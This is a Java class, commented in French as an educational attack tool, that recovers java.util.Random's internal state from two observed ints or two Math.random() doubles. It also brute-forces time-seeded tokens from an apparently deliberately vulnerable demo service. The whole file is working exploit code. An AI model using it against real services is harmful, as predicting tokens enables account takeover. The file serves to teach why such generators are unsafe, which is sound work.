import java.util.ArrayList;
import java.util.List;

// Outil d'attaque pédagogique : retrouve l'état interne de java.util.Random
// et prédit les valeurs suivantes. Tout repose sur le fait que l'algorithme est
// public (Javadoc de java.util.Random) et que son état ne fait que 48 bits.
public final class RandomCracker {

    static final long MULTIPLIER = 0x5DEECE66DL;
    static final long ADDEND = 0xBL;
    static final long MASK = (1L << 48) - 1;

    private long state;

    private RandomCracker(long state) {
        this.state = state;
    }

    static long step(long s) {
        return (s * MULTIPLIER + ADDEND) & MASK;
    }

    // Même calcul que Random.next(bits).
    private int next(int bits) {
        state = step(state);
        return (int) (state >>> (48 - bits));
    }

    public int nextInt() {
        return next(32);
    }

    public double nextDouble() {
        return (((long) next(26) << 27) + next(27)) * 0x1.0p-53;
    }

    // Attaque 1 : deux nextInt() consécutifs suffisent.
    // Le premier donne les 32 bits du haut de l'état ; il reste 16 bits inconnus,
    // soit 65 536 essais. Le second nextInt() permet de vérifier le bon candidat.
    public static RandomCracker fromTwoInts(int first, int second) {
        long high = (first & 0xFFFFFFFFL) << 16;
        for (long low = 0; low < (1L << 16); low++) {
            long candidate = step(high | low);
            if ((int) (candidate >>> 16) == second) {
                return new RandomCracker(candidate);
            }
        }
        return null; // aucun état cohérent : les valeurs ne viennent pas de java.util.Random
    }

    // Attaque 2 : deux Math.random() suffisent (Math.random utilise un java.util.Random interne).
    // Un double = 26 bits d'un état + 27 bits de l'état suivant.
    // On teste les 2^22 (4 194 304) possibilités pour les bits manquants du premier état.
    // Environ 1 fois sur 32, deux candidats collent à la première valeur :
    // la deuxième valeur observée sert à garder le bon.
    public static RandomCracker fromTwoDoubles(double first, double second) {
        long bits = (long) (first * 0x1.0p53);
        long top26 = bits >>> 27;
        long top27 = bits & ((1L << 27) - 1);
        for (long low = 0; low < (1L << 22); low++) {
            long s1 = (top26 << 22) | low;
            long s2 = step(s1);
            if ((s2 >>> 21) == top27) {
                RandomCracker candidate = new RandomCracker(s2);
                if (candidate.nextDouble() == second) {
                    return candidate; // état placé juste après la deuxième valeur
                }
            }
        }
        return null;
    }

    // Attaque 3 : graine = heure. On regénère le jeton pour chaque milliseconde
    // de la fenêtre où l'attaquant sait que la demande a eu lieu.
    public static List<String> candidatesAroundTime(long approxMillis, long windowMillis) {
        List<String> candidates = new ArrayList<>();
        for (long t = approxMillis - windowMillis; t <= approxMillis + windowMillis; t++) {
            candidates.add(VulnerableTokenService.tokenForSeed(t));
        }
        return candidates;
    }
}
